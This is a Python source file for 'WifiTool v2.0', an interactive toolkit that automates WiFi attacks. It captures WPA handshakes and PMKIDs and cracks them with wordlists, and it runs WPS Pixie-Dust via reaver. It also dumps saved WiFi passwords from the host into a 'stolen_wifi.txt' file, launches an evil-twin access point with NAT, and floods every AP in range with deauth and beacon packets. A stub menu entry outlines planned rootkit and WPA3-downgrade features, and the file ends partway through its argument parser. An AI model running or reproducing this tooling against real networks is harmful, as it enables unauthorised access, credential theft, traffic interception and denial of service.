#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
WifiTool v2.0 — by injectorX69
WiFi auditing toolkit: capture, crack, PMKID, WPS, evil twin, deauth floods.

Linux only (Windows: --steal works via netsh).
Requires: aircrack-ng, hcxdumptool, hcxtools, reaver, wash, hostapd, dnsmasq, mdk4, iw, arp-scan
Run as root. Only attack networks you are allowed to test.
"""

from __future__ import annotations

import argparse
import atexit
import csv
import json
import os
import re
import shutil
import socket
import subprocess
import sys
import tempfile
import time
import urllib.parse
import urllib.request
from datetime import datetime
from pathlib import Path

VERSION = "2.0"
AUTHOR = "injectorX69"
WORKDIR = Path(__file__).resolve().parent / "wifiTool_out"
MON = None


# ------------------------------------------------------------------ colors
class _C:
    enabled = sys.stdout.isatty() and "NO_COLOR" not in os.environ

    def _e(self, n):
        return f"\033[{n}m" if self.enabled else ""

    @property
    def RESET(self): return self._e(0)
    @property
    def BOLD(self): return self._e(1)
    @property
    def DIM(self): return self._e(2)
    @property
    def RED(self): return self._e(31)
    @property
    def GREEN(self): return self._e(32)
    @property
    def YELLOW(self): return self._e(33)
    @property
    def BLUE(self): return self._e(34)
    @property
    def MAGENTA(self): return self._e(35)
    @property
    def CYAN(self): return self._e(36)


C = _C()

BANNER = r'''
 __      __.__  _____.__            __                .__
/  \    /  \__|/ ____\__|         _/  |_  ____   ____ |  |
\   \/\/   /  \   __\|  |  ______ \   __\/  _ \ /  _ \|  |
 \        /|  ||  |  |  | /_____/  |  | (  <_> |  <_> )  |__
  \__/\  / |__||__|  |__|          |__|  \____/ \____/|____/
       \/
'''

MENU = [
    ("1", "Crack WIFI pass", "handshake capture + dictionary attack"),
    ("2", "Steal WIFI", "dump saved WiFi passwords from this machine"),
    ("3", "Password cracker", "aircrack-ng / hashcat on a capture file"),
    ("4", "IP address seeker", "public IP geo-lookup + LAN host discovery"),
    ("5", "Fake wifi", "evil twin AP with NAT via hostapd + dnsmasq"),
    ("6", "DDos wifi", "mass deauth + beacon flood on all APs in range"),
    ("7", "DOS wifi", "targeted infinite deauth flood on one BSSID"),
    ("8", "DDos + Rootkit", "coming soon"),
    ("9", "PMKID attack", "client-less capture via hcxdumptool + hashcat"),
    ("10", "WPS Pixie-Dust", "reaver -K 1 offline WPS attack"),
    ("11", "Scan networks", "passive scan, export CSV"),
    ("12", "Exit", ""),
]


# ------------------------------------------------------------------ helpers
def hr(ch="─", n=88):
    print(C.DIM + ch * n + C.RESET)


def title(t, sub=""):
    hr("=")
    print(f"{C.BOLD}{C.MAGENTA}  {t}{C.RESET}")
    if sub:
        print(f"{C.DIM}  {sub}{C.RESET}")
    hr("=")


def ok(m):   print(f"{C.GREEN}[+] {m}{C.RESET}")
def info(m): print(f"{C.CYAN}[*] {m}{C.RESET}")
def warn(m): print(f"{C.YELLOW}[!] {m}{C.RESET}")
def err(m):  print(f"{C.RED}[-] {m}{C.RESET}")


def ask(prompt, default=""):
    s = f"{C.CYAN}{prompt}{C.RESET}"
    if default:
        s += f" {C.DIM}[{default}]{C.RESET}"
    try:
        v = input(s + ": ").strip()
    except (EOFError, KeyboardInterrupt):
        print()
        return default
    return v or default


def pause(msg="Press Enter to continue..."):
    try:
        input(f"{C.DIM}{msg}{C.RESET}")
    except (EOFError, KeyboardInterrupt):
        print()


def run(cmd, timeout=None):
    try:
        p = subprocess.run(cmd, capture_output=True, text=True,
                           timeout=timeout, errors="replace")
        return p.returncode, (p.stdout or "") + (p.stderr or "")
    except FileNotFoundError:
        name = cmd[0] if isinstance(cmd, (list, tuple)) else str(cmd)
        return 127, f"{name}: not found"
    except subprocess.TimeoutExpired:
        return 124, "timeout"
    except Exception as exc:  # noqa: BLE001
        return 1, str(exc)


def have(tool):
    return shutil.which(tool) is not None


def need(*tools):
    missing = [t for t in tools if not have(t)]
    if missing:
        err("Missing tools: " + ", ".join(missing))
        return False
    return True


def require_root():
    if os.name == "nt":
        return True
    if os.geteuid() != 0:
        warn("Not running as root — most WiFi operations need sudo.")
        if ask("Continue anyway? [y/N]", "n").lower() != "y":
            return False
    return True


def save_found(essid, bssid, secret, kind):
    WORKDIR.mkdir(parents=True, exist_ok=True)
    with open(WORKDIR / "found.txt", "a") as f:
        f.write(f"{datetime.now():%Y-%m-%d %H:%M:%S}\t{kind}\t{essid}\t{bssid}\t{secret}\n")
    ok(f"Saved to {WORKDIR / 'found.txt'}")


def cleanup():
    global MON
    if MON:
        info(f"Restoring {MON} to managed mode")
        disable_monitor(MON)
        MON = None


atexit.register(cleanup)


# ------------------------------------------------------------------ wireless
def list_ifaces():
    rc, out = run(["iw", "dev"])
    ifaces = re.findall(r"Interface\s+(\S+)", out)
    if not ifaces and have("nmcli"):
        rc, out = run(["nmcli", "-t", "-f", "DEVICE,TYPE", "dev"])
        ifaces = [l.split(":")[0] for l in out.splitlines() if l.endswith(":wifi")]
    return ifaces


def enable_monitor(iface):
    if have("airmon-ng"):
        run(["airmon-ng", "check", "kill"], timeout=40)
        rc, out = run(["airmon-ng", "start", iface], timeout=40)
        m = re.search(r"on (?:\[[^\]]+\])?(\S+mon)", out) or re.search(r"monitor mode.*on (\S+)", out)
        if m:
            return m.group(1).strip(". ")
    run(["ip", "link", "set", iface, "down"])
    run(["iw", iface, "set", "type", "monitor"])
    run(["ip", "link", "set", iface, "up"])
    rc, out = run(["iw", "dev", iface, "info"])
    return iface if "monitor" in out else None


def disable_monitor(mon):
    if have("airmon-ng"):
        run(["airmon-ng", "stop", mon], timeout=30)
        return
    run(["ip", "link", "set", mon, "down"])
    run(["iw", mon, "set", "type", "managed"])
    run(["ip", "link", "set", mon, "up"])


def ensure_monitor(iface=None):
    global MON
    if not iface:
        ifaces = list_ifaces()
        if not ifaces:
            err("No wireless interface found.")
            return None
        print("Interfaces: " + ", ".join(ifaces))
        iface = ask("Wireless interface", ifaces[0])
    MON = enable_monitor(iface)
    if not MON:
        err("Could not enable monitor mode.")
        return None
    ok(f"Monitor interface: {MON}")
    return MON


def parse_airodump_csv(path):
    nets, in_ap = [], False
    try:
        with open(path, newline="", errors="replace") as f:
            rows = list(csv.reader(f))
    except OSError:
        return nets
    for row in rows:
        if not row:
            if in_ap:
                break
            continue
        if row[0].strip() == "BSSID":
            in_ap = True
            continue
        if not in_ap or len(row) < 14:
            continue
        bssid = row[0].strip()
        if not re.fullmatch(r"(?:[0-9A-Fa-f]{2}:){5}[0-9A-Fa-f]{2}", bssid):
            continue
        nets.append({"bssid": bssid.upper(), "channel": row[3].strip() or "?",
                     "power": row[8].strip(), "privacy": row[5].strip() or "OPEN",
                     "essid": row[13].strip() or "<hidden>"})
    return nets


def scan_iw(mon):
    rc, out = run(["iw", "dev", mon, "scan"], timeout=60)
    nets, cur = [], None
    for line in out.splitlines():
        line = line.strip()
        m = re.match(r"BSS ([0-9a-fA-F:]{17})", line)
        if m:
            cur = {"bssid": m.group(1).upper(), "channel": "?", "power": "",
                   "privacy": "OPEN", "essid": "<hidden>"}
            nets.append(cur)
            continue
        if cur is None:
            continue
        if line.startswith("signal:"):
            cur["power"] = line.split(":", 1)[1].strip().split()[0]
        elif "DS Parameter set" in line:
            cur["channel"] = line.split(":")[-1].strip()
        elif line.startswith("SSID:"):
            cur["essid"] = line.split(":", 1)[1].strip() or "<hidden>"
        elif line.startswith(("RSN:", "WPA:")):
            cur["privacy"] = "WPA2" if "RSN" in line else "WPA"
        elif line.startswith("capability:") and "Privacy" in line and cur["privacy"] == "OPEN":
            cur["privacy"] = "WEP"
    return nets


def scan(mon, seconds=14):
    if have("airodump-ng"):
        tmp = Path(tempfile.mkdtemp(prefix="wifitool_"))
        base = tmp / "scan"
        proc = subprocess.Popen(
            ["airodump-ng", "-w", str(base), "--output-format", "csv",
             "--write-interval", "1", mon],
            stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        try:
            time.sleep(seconds)
        finally:
            proc.terminate()
            try:
                proc.wait(5)
            except Exception:
                proc.kill()
        nets, seen = [], set()
        for f in sorted(tmp.glob("*.csv")):
            for n in parse_airodump_csv(f):
                if n["bssid"] not in seen:
                    seen.add(n["bssid"])
                    nets.append(n)
        if nets:
            return nets
    return scan_iw(mon)


def show_nets(nets):
    print(f"\n{C.BOLD}{'#':<4}{'BSSID':<20}{'CH':<4}{'PWR':<6}{'ENC':<8}ESSID{C.RESET}")
    for i, n in enumerate(nets, 1):
        print(f"{i:<4}{n['bssid']:<20}{n['channel']:<4}{n['power']:<6}{n['privacy']:<8}{n['essid']}")
    print()


def pick_network(nets, allow_all=False):
    raw = ask("Target number" + (" (or 'all')" if allow_all else ""))
    if allow_all and raw.lower() == "a":
        return nets
    if not raw.isdigit() or not (1 <= int(raw) <= len(nets)):
        return []
    return [nets[int(raw) - 1]]


def select_target(mon, bssid=None, channel=None, seconds=14):
    """Return (bssid, channel, essid) — from args or interactive scan."""
    if bssid:
        return bssid.upper(), channel or "6", "?"
    info(f"Scanning for {seconds} s...")
    nets = scan(mon, seconds)
    if not nets:
        err("No networks found.")
        return None
    show_nets(nets)
    sel = pick_network(nets)
    if not sel:
        return None
    t = sel[0]
    return t["bssid"], t["channel"], t["essid"]


# ------------------------------------------------------------------ 11. scan
def scan_only(iface=None, seconds=14, export=True):
    title("11. SCAN NETWORKS", "passive scan of surrounding APs")
    if not require_root():
        return []
    mon = ensure_monitor(iface)
    if not mon:
        return []
    info(f"Scanning for {seconds} s...")
    nets = scan(mon, seconds)
    if not nets:
        err("Nothing found.")
        return []
    nets.sort(key=lambda n: n["essid"].lower())
    show_nets(nets)
    if export and nets:
        WORKDIR.mkdir(parents=True, exist_ok=True)
        out = WORKDIR / f"scan_{datetime.now():%Y%m%d_%H%M%S}.csv"
        with open(out, "w", newline="") as f:
            w = csv.DictWriter(f, fieldnames=["bssid", "channel", "power", "privacy", "essid"])
            w.writeheader()
            w.writerows(nets)
        ok(f"{len(nets)} AP(s) exported to {out}")
    return nets


# ------------------------------------------------------------------ 1. crack
def crack_wifi(iface=None, bssid=None, wordlist=None, seconds=14, channel=None):
    title("1. CRACK WIFI PASS", "WPA/WPA2 handshake capture + dictionary attack")
    if not require_root() or not need("aircrack-ng", "airodump-ng"):
        return
    if not have("aireplay-ng"):
        warn("aireplay-ng missing — forced deauth disabled")
    mon = ensure_monitor(iface)
    if not mon:
        return

    tgt = select_target(mon, bssid, channel, seconds)
    if not tgt:
        return
    bssid, ch, essid = tgt

    wl = Path(wordlist or ask("Wordlist", "/usr/share/wordlists/rockyou.txt"))
    if not wl.is_file():
        err(f"Wordlist not found: {wl}")
        return

    WORKDIR.mkdir(parents=True, exist_ok=True)
    base = WORKDIR / f"cap_{bssid.replace(':', '')}_{datetime.now():%Y%m%d_%H%M%S}"
    log = Path(str(base) + ".log")

    info(f"Locking channel {ch} on {bssid} — handshake may take 10–120 s (Ctrl+C aborts)")
    got = False
    with open(log, "w") as logf:
        proc = subprocess.Popen(
            ["airodump-ng", "--bssid", bssid, "-c", ch, "-w", str(base), mon],
            stdout=logf, stderr=subprocess.STDOUT, text=True)
        try:
            for _ in range(60):
                time.sleep(3)
                txt = log.read_text(errors="replace") if log.exists() else ""
                if "WPA handshake" in txt:
                    got = True
                    break
                if have("aireplay-ng"):
                    run(["aireplay-ng", "--deauth", "4", "-a", bssid, mon], timeout=25)
        except KeyboardInterrupt:
            warn("Capture interrupted.")
        finally:
            proc.terminate()
            try:
                proc.wait(5)
            except Exception:
                proc.kill()

    ok("Handshake captured.") if got else warn("No handshake confirmed — trying anyway.")
    caps = sorted(WORKDIR.glob(base.name + "*.cap"))
    if not caps:
        err("No capture file produced.")
        return
    capfile = caps[-1]
    info(f"Capture: {capfile}")

    info("Cracking with aircrack-ng...")
    rc, out = run(["aircrack-ng", "-w", str(wl), "-b", bssid, str(capfile)])
    print(out)
    m = re.search(r"KEY FOUND!\s*\[\s*(.+?)\s*\]", out)
    if m:
        ok(f"PASSWORD FOUND: {m.group(1)}")
        save_found(essid, bssid, m.group(1), "handshake")
    else:
        err("Password not in wordlist.")


# ------------------------------------------------------------------ 2. steal
def steal_wifi():
    title("2. STEAL WIFI", "saved WiFi credentials on this machine")
    results = []

    if os.name == "nt":
        rc, out = run(["netsh", "wlan", "show", "profiles"])
        names = re.findall(r"(?:All User Profile|所有用户配置文件)\s*:\s*(.+)", out)
        if not names:
            names = [l.split(":", 1)[1] for l in out.splitlines() if ":" in l]
        for n in names:
            n = n.strip()
            if not n:
                continue
            rc, o2 = run(["netsh", "wlan", "show", "profile", f"name={n}", "key=clear"])
            m = re.search(r"(?:Key Content|关键内容)\s*:\s*(.+)", o2)
            if m:
                results.append((n, m.group(1).strip(), "netsh"))
    else:
        if have("nmcli"):
            rc, out = run(["nmcli", "-t", "-f", "NAME,TYPE", "connection", "show"])
            for line in out.splitlines():
                if ":802-11-wireless" not in line:
                    continue
                name = line.rsplit(":802-11-wireless", 1)[0].replace("\\:", ":")
                rc, o2 = run(["nmcli", "-s", "-g",
                              "802-11-wireless-security.psk", "connection", "show", name])
                psk = o2.strip().splitlines()
                if psk and psk[0].strip():
                    results.append((name, psk[0].strip(), "NetworkManager"))
        for path in [*Path("/etc/NetworkManager/system-connections").glob("*"),
                     Path("/etc/wpa_supplicant/wpa_supplicant.conf")]:
            try:
                txt = path.read_text(errors="replace")
            except OSError:
                continue
            ssids = re.findall(r'ssid="?([^"\n]+)"?', txt)
            psks = re.findall(r'(?:psk|password)="?([^"\n]+)"?', txt)
            for s, p in zip(ssids, psks):
                if p and not p.startswith("$"):
                    results.append((s.strip(), p.strip(), str(path)))

    if not results:
        err("Nothing found (run as root; profiles must exist).")
        return

    seen, uniq = set(), []
    for r in results:
        if (r[0], r[1]) not in seen:
            seen.add((r[0], r[1]))
            uniq.append(r)

    print(f"\n{C.BOLD}{'SSID':<28}{'PSK':<32}SOURCE{C.RESET}")
    hr("-")
    for ssid, psk, src in uniq:
        print(f"{ssid[:27]:<28}{psk[:31]:<32}{C.DIM}{src}{C.RESET}")
    hr("-")

    WORKDIR.mkdir(parents=True, exist_ok=True)
    out_file = WORKDIR / "stolen_wifi.txt"
    with open(out_file, "a") as f:
        f.write(f"\n# {datetime.now():%Y-%m-%d %H:%M:%S}\n")
        for ssid, psk, src in uniq:
            f.write(f"{ssid}\t{psk}\t{src}\n")
    ok(f"{len(uniq)} credential(s) saved to {out_file}")


# ------------------------------------------------------------------ 3. cracker
def password_cracker(capfile=None, wordlist=None, bssid=None):
    title("3. PASSWORD CRACKER", "aircrack-ng / hashcat on an existing capture")
    cap = Path(capfile or ask("Capture file (.cap/.pcap/.22000/.16800/.hccapx)"))
    if not cap.is_file():
        err("File not found.")
        return
    wl = Path(wordlist or ask("Wordlist", "/usr/share/wordlists/rockyou.txt"))
    if not wl.is_file():
        err("Wordlist not found.")
        return

    WORKDIR.mkdir(parents=True, exist_ok=True)
    pot = WORKDIR / "hashcat.pot"

    if cap.suffix.lower() in (".22000", ".16800", ".hccapx") and have("hashcat"):
        info("hashcat mode 22000")
        run(["hashcat", "-m", "22000", "-a", "0", str(cap), str(wl),
             "--potfile-path", str(pot), "--quiet"], timeout=None)
        rc, out = run(["hashcat", "-m", "22000", str(cap),
                       "--potfile-path", str(pot), "--show"])
        if out.strip():
            ok("Recovered:")
            print(out)
        else:
            err("Not found in this wordlist.")
        return

    if not need("aircrack-ng"):
        return
    cmd = ["aircrack-ng", "-w", str(wl)]
    if bssid or ask("BSSID (blank = auto from file)", ""):
        cmd += ["-b", bssid or ask("BSSID", "")]
    cmd.append(str(cap))
    info("Running aircrack-ng...")
    rc, out = run(cmd)
    print(out)
    m = re.search(r"KEY FOUND!\s*\[\s*(.+?)\s*\]", out)
    ok(f"PASSWORD FOUND: {m.group(1)}") if m else err("Not found in this wordlist.")


# ------------------------------------------------------------------ 9. PMKID
def pmkid_attack(iface=None, bssid=None, wordlist=None, seconds=60, channel=None):
    title("9. PMKID ATTACK", "client-less RSN PMKID capture (hcxdumptool)")
    if not require_root() or not need("hcxdumptool", "hcxpcapngtool"):
        return
    mon = ensure_monitor(iface)
    if not mon:
        return
    tgt = select_target(mon, bssid, channel, 14)
    if not tgt:
        return
    bssid, ch, essid = tgt
    wl = Path(wordlist or ask("Wordlist", "/usr/share/wordlists/rockyou.txt"))

    run(["airmon-ng", "check", "kill"], timeout=40)
    WORKDIR.mkdir(parents=True, exist_ok=True)
    stem = WORKDIR / f"pmkid_{bssid.replace(':', '')}_{datetime.now():%Y%m%d_%H%M%S}"
    dump = Path(str(stem) + ".pcapng")
    hashf = Path(str(stem) + ".22000")

    rc, ver = run(["hcxdumptool", "--version"])
    major = re.search(r"\b(\d+)\.", ver)
    v7 = bool(major) and int(major.group(1)) >= 7
    cmd = ["hcxdumptool", "-i", mon] + (["-w"] if v7 else ["-o"]) + [str(dump)]
    cmd += [f"--filterlist_ap={bssid}", "--filtermode=2"]

    info(f"Listening for PMKID on {bssid} for {seconds}s (no client needed)")
    run(cmd, timeout=seconds)

    if not dump.exists():
        err("No dump created — driver may not support PMKID.")
        return
    rc, out = run(["hcxpcapngtool", "-o", str(hashf), str(dump)])
    if "PMKID" not in out or not hashf.exists() or hashf.stat().st_size == 0:
        warn("No PMKID in capture (AP may not be vulnerable).")
        return
    ok(f"PMKID captured → {hashf}")

    if have("hashcat"):
        info("Cracking with hashcat -m 22000")
        pot = WORKDIR / "hashcat.pot"
        run(["hashcat", "-m", "22000", "-a", "0", str(hashf), str(wl),
             "--potfile-path", str(pot), "--quiet"], timeout=None)
        rc, out = run(["hashcat", "-m", "22000", str(hashf),
                       "--potfile-path", str(pot), "--show"])
        m = re.search(r":[0-9a-f]{32}:([^\s:]+)", out)
        if m:
            ok(f"PASSWORD FOUND: {m.group(1)}")
            save_found(essid, bssid, m.group(1), "pmkid")
        else:
            err("Not found in this wordlist.")
    elif have("aircrack-ng"):
        rc, out = run(["aircrack-ng", "-w", str(wl), "-b", bssid, str(hashf)])
        print(out)
    else:
        warn(f"Install hashcat to crack {hashf}")


# ------------------------------------------------------------------ 10. WPS
def wps_attack(iface=None, bssid=None, channel=None):
    title("10. WPS PIXIE-DUST", "offline WPS PIN recovery (reaver)")
    if not require_root() or not need("reaver", "wash"):
        return
    mon = ensure_monitor(iface)
    if not mon:
        return

    if not bssid:
        info("Scanning for WPS-enabled APs (30 s)...")
        rc, out = run(["wash", "-i", mon, "-C"], timeout=40)
        rows = []
        for line in out.splitlines():
            m = re.match(r"^([0-9A-Fa-f:]{17})\s+(\d+)\s+.*?\s(\S+)\s*$", line.strip())
            if m:
                rows.append({"bssid": m.group(1).upper(), "channel": m.group(2),
                             "essid": m.group(3), "power": "", "privacy": "WPS"})
        if not rows:
            err("No WPS networks found.")
            return
        show_nets(rows)
        sel = pick_network(rows)
        if not sel:
            return
        bssid, channel = sel[0]["bssid"], sel[0]["channel"]

    ch = channel or ask("Channel", "6")
    info(f"Pixie-Dust on {bssid} (ch {ch}) — usually 30–120 s")
    rc, out = run(["reaver", "-i", mon, "-b", bssid, "-c", ch,
                   "-K", "1", "-vv", "--no-nacks"], timeout=300)
    print(out)
    m = re.search(r"WPA PSK:\s*'([^']+)'", out) or re.search(r"WPS PIN:\s*'([^']+)'", out)
    if m:
        ok(f"RESULT: {m.group(1)}")
        save_found("?", bssid, m.group(1), "wps")
    else:
        err("Pixie-Dust failed — try `reaver -i MON -b BSSID -c CH -vv` (PIN brute force).")


# ------------------------------------------------------------------ 4. ip
def ip_seeker(target=None):
    title("4. IP ADDRESS SEEKER", "public IP geo-lookup + local LAN discovery")
    target = target or ask("IP / hostname (blank = this machine's public IP)")
    if not target:
        try:
            target = urllib.request.urlopen("https://api.ipify.org", timeout=8).read().decode().strip()
        except Exception as exc:  # noqa: BLE001
            err(f"Public IP lookup failed: {exc}")
            return
    info(f"Target: {target}")
    try:
        print(f"  rDNS   : {socket.gethostbyaddr(target)[0]}")
    except Exception:  # noqa: BLE001
        print("  rDNS   : n/a")

    try:
        url = ("http://ip-api.com/json/" + urllib.parse.quote(target) +
               "?fields=status,message,country,regionName,city,zip,lat,lon,isp,org,as,timezone,query")
        data = json.loads(urllib.request.urlopen(url, timeout=10).read())
        if data.get("status") == "success":
            hr("-")
            for label, key in [("IP", "query"), ("Country", "country"), ("Region", "regionName"),
                               ("City", "city"), ("ZIP", "zip"), ("ISP", "isp"),
                               ("Org", "org"), ("ASN", "as"), ("Timezone", "timezone")]:
                print(f"  {label:<9}: {data.get(key, '')}")
            print(f"  {'Coords':<9}: {data.get('lat')}, {data.get('lon')}")
            print(f"  {'Map':<9}: https://www.openstreetmap.org/?mlat={data.get('lat')}&mlon={data.get('lon')}")
            hr("-")
        else:
            warn(f"Geo lookup: {data.get('message', 'failed')}")
    except Exception as exc:  # noqa: BLE001
        err(f"Geo lookup failed: {exc}")

    print()
    info("Local interfaces")
    print(run(["ip", "-brief", "addr"] if os.name != "nt" else ["ipconfig"])[1].strip() or "n/a")
    info("Neighbour / ARP table")
    print(run(["ip", "neigh"])[1].strip() or "empty")

    if have("arp-scan") and os.name != "nt" and ask("arp-scan the local subnet? [y/N]", "n").lower() == "y":
        iface = ask("Interface", (list_ifaces() or ["eth0"])[0])
        print(run(["arp-scan", "--interface", iface, "--localnet"], timeout=180)[1])


# ------------------------------------------------------------------ 5. fake ap
def fake_wifi(ap_if=None, up_if=None, ssid=None, bssid=None, channel=None, psk=None):
    title("5. FAKE WIFI", "evil twin AP (hostapd + dnsmasq + NAT)")
    if os.name == "nt":
        err("Linux only.")
        return
    if not require_root() or not need("hostapd", "dnsmasq"):
        return

    if not ap_if:
        ifaces = list_ifaces()
        if not ifaces:
            err("No wireless interface.")
            return
        ap_if = ask("AP interface", ifaces[0])
    up_if = up_if or ask("Uplink (internet) interface", "eth0")
    ssid = ssid or ask("Fake SSID", "FreeWiFi")
    bssid = bssid if bssid is not None else ask("Spoofed BSSID (blank = driver default)", "")
    ch = channel or ask("Channel", "6")
    psk = psk if psk is not None else ask("WPA2 passphrase (blank = open)", "")

    WORKDIR.mkdir(parents=True, exist_ok=True)
    hp, dp = WORKDIR / "hostapd.conf", WORKDIR / "dnsmasq.conf"

    lines = [f"interface={ap_if}", "driver=nl80211", f"ssid={ssid}",
             "hw_mode=g", f"channel={ch}", "auth_algs=1", "ignore_broadcast_ssid=0"]
    if bssid:
        lines.append(f"bssid={bssid}")
    if psk:
        lines += ["wpa=2", f"wpa_passphrase={psk}", "wpa_key_mgmt=WPA-PSK", "rsn_pairwise=CCMP"]
    hp.write_text("\n".join(lines) + "\n")

    dp.write_text(f"interface={ap_if}\n"
                  "dhcp-range=10.0.0.10,10.0.0.100,8h\n"
                  "dhcp-option=3,10.0.0.1\n"
                  "dhcp-option=6,10.0.0.1\n"
                  "server=1.1.1.1\n"
                  "log-dhcp\n"
                  f"dhcp-leasefile={WORKDIR / 'leases'}\n")

    script = WORKDIR / "fakewifi.sh"
    script.write_text(
        "#!/bin/bash\n"
        f"ip addr flush dev {ap_if}\nip addr add 10.0.0.1/24 dev {ap_if}\nip link set {ap_if} up\n"
        "sysctl -w net.ipv4.ip_forward=1\n"
        f"iptables -t nat -A POSTROUTING -o {up_if} -j MASQUERADE\n"
        f"iptables -A FORWARD -i {ap_if} -o {up_if} -j ACCEPT\n"
        f"iptables -A FORWARD -i {up_if} -o {ap_if} -m state --state RELATED,ESTABLISHED -j ACCEPT\n"
        f"hostapd {hp} &\ndnsmasq -C {dp} --no-daemon &\nwait\n")
    script.chmod(0o755)

    info("Bringing up rogue AP...")
    run(["ip", "addr", "flush", "dev", ap_if])
    run(["ip", "addr", "add", "10.0.0.1/24", "dev", ap_if])
    run(["ip", "link", "set", ap_if, "up"])
    run(["sysctl", "-w", "net.ipv4.ip_forward=1"])
    run(["iptables", "-t", "nat", "-A", "POSTROUTING", "-o", up_if, "-j", "MASQUERADE"])
    run(["iptables", "-A", "FORWARD", "-i", ap_if, "-o", up_if, "-j", "ACCEPT"])
    run(["iptables", "-A", "FORWARD", "-i", up_if, "-o", ap_if,
         "-m", "state", "--state", "RELATED,ESTABLISHED", "-j", "ACCEPT"])

    ap = subprocess.Popen(["hostapd", str(hp)])
    time.sleep(2)
    dh = subprocess.Popen(["dnsmasq", "-C", str(dp), "--no-daemon"])

    ok(f"AP '{ssid}' live on {ap_if} ch {ch}")
    info(f"Configs + reusable script: {WORKDIR}")
    info("Enter = list clients / q = stop")
    try:
        while ask("Command", "") != "q":
            print(run(["iw", "dev", ap_if, "station", "dump"])[1].strip() or "no clients yet")
            try:
                print((WORKDIR / "leases").read_text().strip() or "no leases")
            except OSError:
                pass
    finally:
        for p in (dh, ap):
            p.terminate()
        warn("Stopped. Flush NAT: iptables -t nat -F && iptables -F")


# ------------------------------------------------------------------ 6. ddos
def ddos_wifi(iface=None, seconds=120):
    title("6. DDOS WIFI", "deauth flood on every visible AP + beacon flood")
    if not require_root() or not need("aireplay-ng"):
        return
    mon = ensure_monitor(iface)
    if not mon:
        return
    info("Scanning targets...")
    nets = scan(mon, 14)
    if not nets:
        err("No APs found.")
        return
    show_nets(nets)
    sel = pick_network(nets, allow_all=True) or []
    if not sel:
        return
    dur = int(ask("Duration in seconds", str(seconds)) or seconds)

    procs = [subprocess.Popen(["aireplay-ng", "--deauth", "0", "-a", n["bssid"], mon],
                              stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
             for n in sel]
    ok(f"{len(procs)} deauth flood(s) running")

    if have("mdk4"):
        WORKDIR.mkdir(parents=True, exist_ok=True)
        beacon = WORKDIR / "beacons.txt"
        beacon.write_text("\n".join(n["essid"] for n in nets if n["essid"] != "<hidden>") + "\n")
        procs.append(subprocess.Popen(["mdk4", mon, "b", "-f", str(beacon)],
                                      stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL))
        ok("Beacon flood started (mdk4)")

    info(f"Flooding {dur}s — Ctrl+C stops early")
    try:
        time.sleep(dur)
    except KeyboardInterrupt:
        pass
    finally:
        for p in procs:
            p.terminate()
    ok("Flood stopped.")


# ------------------------------------------------------------------ 7. dos
def dos_wifi(iface=None, bssid=None, channel=None):
    title("7. DOS WIFI", "targeted infinite deauth flood")
    if not require_root() or not need("aireplay-ng"):
        return
    mon = ensure_monitor(iface)
    if not mon:
        return
    tgt = select_target(mon, bssid, channel, 14)
    if not tgt:
        return
    bssid, ch, essid = tgt
    run(["iw", "dev", mon, "set", "channel", ch])

    warn(f"Deauth flood on {essid} ({bssid}) — Ctrl+C to stop")
    p = subprocess.Popen(["aireplay-ng", "--deauth", "0", "-a", bssid, mon])
    try:
        while p.poll() is None:
            time.sleep(1)
    except KeyboardInterrupt:
        p.terminate()
        ok("Stopped.")


# ------------------------------------------------------------------ 8. soon
def ddos_rootkit():
    title("8. DDOS + ROOTKIT", "coming soon")
    print(f"""
  {C.DIM}Planned:{C.RESET}
   - kernel-level injection module
   - persistent deauth daemon (systemd unit)
   - ARP/DNS spoof for the fake AP
   - WPA3-SAE downgrade helper
""")


# ------------------------------------------------------------------ ui
def menu():
    print(f"{C.BOLD}{C.MAGENTA}  WiFiTool v{VERSION}{C.RESET}{C.DIM}   by {AUTHOR}{C.RESET}")
    hr()
    for num, name, sub in MENU:
        print(f"   {C.CYAN}[{num}]{C.RESET} {C.BOLD}{name:<20}{C.RESET} {C.DIM}{sub}{C.RESET}")
    hr()


def deps():
    tools = ["aircrack-ng", "hcxdumptool", "hcxpcapngtool", "reaver", "wash",
             "iw", "hostapd", "dnsmasq", "mdk4", "arp-scan", "hashcat"]
    print(C.DIM + "  deps: " + C.RESET + "  ".join(
        (C.GREEN + t + C.RESET) if have(t) else (C.RED + t + C.RESET) for t in tools))
    if os.name != "nt" and os.geteuid() != 0:
        print(f"{C.YELLOW}  [!] not root — run with sudo{C.RESET}")
    print()


def banner():
    os.system("clear" if os.name != "nt" else "cls")
    print(C.MAGENTA + BANNER + C.RESET)
    print(f"{C.BOLD}{C.CYAN}         W i F i T o o l   v{VERSION}{C.RESET}{C.DIM}   by {AUTHOR}{C.RESET}")


def interactive():
    handlers = {"1": crack_wifi, "2": steal_wifi, "3": password_cracker,
                "4": ip_seeker, "5": fake_wifi, "6": ddos_wifi, "7": dos_wifi,
                "8": ddos_rootkit, "9": pmkid_attack, "10": wps_attack,
                "11": scan_only}
    try:
        while True:
            banner()
            menu()
            deps()
            choice = ask("Select")
            if choice == "12":
                print(f"\n{C.GREEN}bye — injectorX69{C.RESET}\n")
                return
            fn = handlers.get(choice)
            if not fn:
                warn("Invalid choice.")
                time.sleep(1)
                continue
            try:
                fn()
            except KeyboardInterrupt:
                print()
                warn("Aborted.")
            except Exception as exc:  # noqa: BLE001
                err(f"{type(exc).__name__}: {exc}")
            pause()
    except KeyboardInterrupt:
        print(f"\n{C.GREEN}bye{C.RESET}\n")


def build_parser():
    p = argparse.ArgumentParser(
        prog="wifitool", description=f"WifiTool v{VERSION} by {AUTHOR}",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="Examples:\n"
               "  wifitool --scan wlan0\n"
               "  wifitool --crack wlan0 --bssid AA:BB:CC:DD:EE:FF --wordlist rockyou.txt\n"
               "  wifitool --pmkid wlan0 --bssid AA:BB:CC:DD:EE:FF --wordlist rockyou.txt\n"
               "  wifitool --ip 8.8.8.8\n"
               "  wifitool --steal\n")
    p.add_argument("--scan", nargs="?", const="", metavar="IFACE", help="scan networks and export CSV")
    p.add_argument("--crack", nargs="?", const="", metavar="IFACE", help="capture handshake and crack it")
    p.add_argument("--pmkid", nargs="?", const="", metavar="IFACE", help="PMKID capture and crack")
    p.add_argument("--wps", nargs="?", const="", metavar="IFACE", help="WPS Pixie-Dust")
    p.add_argument("--dos", nargs="?", const="", metavar="IFACE", help="targeted deauth flood")
